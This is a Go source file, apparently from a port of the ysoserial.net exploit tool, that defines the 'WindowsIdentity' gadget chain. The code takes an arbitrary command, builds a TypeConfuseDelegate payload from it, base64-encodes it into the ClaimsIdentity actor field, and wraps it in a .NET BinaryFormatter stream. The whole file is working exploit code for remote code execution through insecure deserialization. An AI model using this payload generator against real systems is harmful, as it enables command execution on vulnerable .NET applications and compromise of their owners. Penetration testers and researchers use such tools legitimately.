package gadgetchains

import (
	"encoding/base64"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type WindowsIdentity struct {
	*types.SerializedStream
}

func (g *WindowsIdentity) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *WindowsIdentity) Generate(cmd string) (ISerializedStream, error) {
	tcd := &TypeConfuseDelegate{}
	innerStream, err := tcd.Generate(cmd)
	if err != nil {
		return nil, err
	}

	stream := types.NewSerializedStream()
	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(&types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       1,
			Name:        "System.Security.Principal.WindowsIdentity",
			MemberNames: []string{"System.Security.ClaimsIdentity.actor"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.BinaryType_String},
		},
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 2, String: base64.StdEncoding.EncodeToString(innerStream.GetStream().ToBytes())},
		},
	})
	stream.AddRecord(&types.MessageEnd{})
	return &WindowsIdentity{stream}, nil
}
